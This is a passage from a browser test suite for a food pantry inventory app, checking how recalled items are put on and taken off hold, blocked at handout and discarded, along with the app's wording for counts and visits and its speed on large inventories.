    assert.match(await page.locator(".itemrow").textContent(), /On hold/);

    await open(page, "home");
    const todo = page.locator("#todo-list .todo-item").first();
    assert.match(await todo.textContent(), /Decide about 4 jars of Peanut butter.*On hold since .*: recalled, FDA notice, lot 4412\./);

    await open(page, "handout");
    assert.match(await row(page, "Peanut butter").textContent(), /6 jars on hand/);
    assert.match(await row(page, "Peanut butter").textContent(), new RegExp(`Leave the ones dated ${await words(soon)}\\. They're on hold`));
    await qty(page, "Peanut butter").fill("7");
    assert.match(await row(page, "Peanut butter").textContent(), /Only 6 jars can be handed out\. 4 more are on hold\./);
    await page.click("#log-save");
    assert.match(await page.textContent("#log-status"), /Not saved.*only 6 jars/);
    assert.equal(await qty(page, "Peanut butter").evaluate((n) => n === document.activeElement), true, "the box to correct is ready to type in");
    await qty(page, "Peanut butter").fill("6");
    await page.click("#log-save");
    assert.match(await toastText(page), /Visit saved/);
    assert.deepEqual(await lotsOf(page, "Peanut butter"), [`4@${soon}`]);

    await open(page, "reports");
    await page.selectOption("#history-type", "hold");
    const entry = page.locator("#history-list > li");
    assert.equal(await entry.count(), 1);
    assert.match(await entry.textContent(), /Put on hold.*Peanut butter, 4 jars.*Recalled.*FDA notice, lot 4412/s);
    assert.equal(await entry.getByRole("button", { name: /Undo/ }).count(), 0);

    await openItem(page, "Peanut butter");
    await item(page).getByRole("button", { name: "Take off hold" }).click();
    await form.getByLabel("Note").fill("Ours has another lot number");
    await form.getByRole("button", { name: "Take off hold" }).click();
    assert.match(await toastText(page), /Took 4 jars of Peanut butter off hold/);
    assert.doesNotMatch(await item(page).locator(".lotlist").textContent(), /On hold/);
    await page.click("#toast button");
    assert.match(await item(page).locator(".lotlist").textContent(), /On hold/, "undo puts it on hold again");
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("searching for or scanning food that is on hold says not to hand it out", async () => {
    const { page, context, problems } = await withButter(PHONE);
    await open(page, "handout");
    await qty(page, "Peanut butter").fill("2");
    await qty(page, "Rice").fill("1");
    // A coordinator puts all of it on hold in another window while this visit is being packed.
    const other = await context.newPage();
    await other.goto(base);
    await openItem(other, "Peanut butter");
    await item(other).getByRole("button", { name: "Put on hold" }).click();
    await other.locator("#hold-form").getByRole("button", { name: "Put on hold" }).click();
    await page.waitForSelector("#log-notes:not([hidden])");
    assert.match(await page.textContent("#log-notes"), /Peanut butter is on hold, so it was taken off this list\. Take it out of the bag/);
    assert.equal(await qty(page, "Rice").inputValue(), "1");

    await page.fill("#log-search", "peanut");
    const found = row(page, "Peanut butter");
    assert.match(await found.textContent(), /On hold.*Don't hand it out/s);
    assert.equal(await found.locator("input").count(), 0);
    await page.fill("#log-search", "051500255162");
    await page.press("#log-search", "Enter");
    assert.match(await toastText(page), /Peanut butter is on hold\. Don't hand it out\./);
    await page.click("#log-type");
    await page.fill("#log-text", "2 peanut butter");
    await page.click("#log-read");
    assert.match(await page.textContent("#log-notes"), /Peanut butter is on hold/);
    assert.deepEqual((await saved(page)).items[0].holds.map((h) => h.why), ["Recalled", "Recalled"]);
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("a hold survives edits, deliveries and spreadsheets, and ends with the food thrown out as recalled", async () => {
    const { page, context, problems, soon } = await withButter();
    await openItem(page, "Peanut butter");
    await item(page).getByRole("button", { name: "Put on hold" }).click();
    await page.locator("#hold-form").getByRole("checkbox").nth(1).uncheck();
    await page.locator("#hold-form").getByRole("button", { name: "Put on hold" }).click();

    await page.click("#edit-item");
    assert.deepEqual(await page.locator("#lot-rows .lot-date").evaluateAll((all) => all.map((i) => i.disabled)), [true, false]);
    await page.fill("#item-form [name=name]", "Peanut butter, creamy");
    await page.click("#save-btn");
    const holds = async () => ((await saved(page)).items.find((i) => i.id === "pb").holds || []).map((h) => h.expires);
    assert.deepEqual(await holds(), [soon]);

    await open(page, "receive");
    await qty(page, "Peanut butter").fill("3");
    await row(page, "Peanut butter").locator("input[type=date]").first().fill(soon);
    assert.match(await row(page, "Peanut butter").textContent(), /That date is on hold, so this will be on hold too/);
    await page.click("#log-save");
    assert.equal(await page.evaluate(() => window.PantryLogic.usableQuantity(JSON.parse(localStorage.getItem("pantry.data.v2")).items[0], new Date())), 6);

    // A file without the column changes the stock and not the hold.
    await open(page, "settings");
    await page.setInputFiles("#import-csv", { name: "stock.csv", mimeType: "text/csv", buffer: Buffer.from(`name,unit,quantity,expires\n"Peanut butter, creamy",jars,9,${soon}\n`) });
    await page.click("#confirm-import");
    assert.deepEqual([await lotsOf(page, "Peanut butter, creamy"), await holds()], [[`9@${soon}`], [soon]]);

    await openItem(page, "Peanut butter");
    await item(page).locator(".lotlist").getByRole("button", { name: "Throw out" }).click();
    assert.match(await toastText(page), /Threw out 9 jars/);
    const last = (await saved(page)).transactions.at(-1);
    assert.deepEqual([last.type, last.reason, last.delta], ["discard", "Recalled", -9]);
    assert.match(await item(page).locator(".lotlist").textContent(), /None left.*still on hold/s);
    await item(page).getByRole("button", { name: "Take off hold" }).click();
    await page.locator("#hold-form").getByRole("button", { name: "Take off hold" }).click();
    assert.deepEqual(await holds(), []);
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("one of something is written as one, and visits are called visits", async () => {
    const { page, context, problems } = await freshPage();
    await page.evaluate((date) => {
      const items = [
        { id: "corn", name: "Corn", unit: "cans", category: "Canned vegetables", par: 12, quantity: 1, expires: date },
        { id: "milk", name: "Milk", unit: "cartons", category: "Dairy & eggs", dateType: "use-by", quantity: 1, expires: "2020-01-01" },
        { id: "rice", name: "Rice", unit: "bags", category: "Grains & pasta", par: 2, quantity: 1, holds: [{ expires: "", why: "Recalled" }] },
      ];
      const t = { recordedAt: new Date().toISOString(), date: window.PantryLogic.formatDate(new Date()), itemId: "corn", itemName: "Corn", unit: "cans", category: "Canned vegetables", lbs: 1 };
      const transactions = [{ ...t, id: "a", type: "receive", delta: 3 }, { ...t, id: "b", type: "distribute", visitId: "v1", delta: -1 }, { ...t, id: "c", type: "distribute", visitId: "v2", delta: -1 }];
      localStorage.setItem("pantry.data.v2", JSON.stringify({ schemaVersion: 4, items, transactions, settings: {}, bags: [] }));
    }, await day(page, 3));
    await page.reload();
    const wrong = /.{0,30}(?<![\d.,])1 (cans|cartons|bags|units|items|lbs|meals|people|visits|households)\b.{0,20}/;
    for (const name of ["home", "plan", "receive", "handout", "count", "discard", "inventory", "reports", "donations"]) {
      await open(page, name);
      const text = await page.locator("main").innerText();
      assert.equal(text.match(wrong)?.[0], undefined, name);
      if (!["home", "handout", "reports"].includes(name)) continue;
      // Someone who comes twice is two visits, and the tracker can't know that they are one household.
      assert.doesNotMatch(text.replace(/this household is taking|people in household|household goods/gi, ""), /household/i, name);
      if (name !== "home") assert.match(text, name === "handout" ? /Today: 2 visits/ : /visits/i);
    }
    await open(page, "reports");
    await page.click("#definitions summary");
    assert.match(await page.innerText("#definitions"), /a household that comes twice is two visits/);
    for (const metric of ["lbs", "units", "visits"]) {
      await page.click(`#metric [data-metric=${metric}]`);
      await page.locator("#weekly-chart .slot").last().focus();
      assert.match(await page.innerText("#weekly-chart .viz-tip"), /2 (lbs|items|visits)/);
      assert.deepEqual((await page.locator("#weekly-chart .slot").evaluateAll((all) => all.map((g) => g.getAttribute("aria-label")))).filter((t) => wrong.test(t)), []);
    }
    for (const name of ["Corn", "Milk", "Rice"]) {
      await openItem(page, name);
      await page.locator("#item-view details summary").first().click().catch(() => {});
      assert.equal((await item(page).innerText()).match(wrong)?.[0], undefined, name);
      await page.keyboard.press("Escape");
    }
    assert.deepEqual(problems, []);
    await context.close();
  });

  test("a large inventory stays quick", async () => {
    const { page, context, problems } = await freshPage(PHONE);
    await page.evaluate(() => {
      const items = Array.from({ length: 2000 }, (_, i) => ({ id: "n" + i, name: `Item ${i}`, quantity: 10, unit: "cans", location: "Shelf " + (i % 40), expires: "2031-01-01" }));
      const transactions = Array.from({ length: 10000 }, (_, i) => ({ id: "t" + i, type: "distribute", date: "2026-11-01", recordedAt: "2026-11-01T10:00:00.000Z", itemId: "n" + (i % 2000), itemName: "Item", unit: "cans", delta: -1, visitId: "v" + (i >> 3) }));
      localStorage.setItem("pantry.data.v2", JSON.stringify({ schemaVersion: 3, items, transactions, settings: {}, bags: [] }));
    });
    await page.reload();
    for (const s of ["home", "plan", "receive", "handout", "count", "inventory", "reports"]) {
      const t = Date.now();
      await open(page, s);
      const ms = Date.now() - t;
      assert.ok(ms < 1500, `${s} took ${ms} ms`);
    }
    await open(page, "receive");
    await page.fill("#log-search", "item 1999");
    await qty(page, "Item 1999").fill("3");
    await page.click("#log-save");
    assert.equal(await page.evaluate(() => JSON.parse(localStorage.getItem("pantry.data.v2")).items[1999].quantity), 13);
    assert.deepEqual(problems, []);
    await context.close();
  });
});
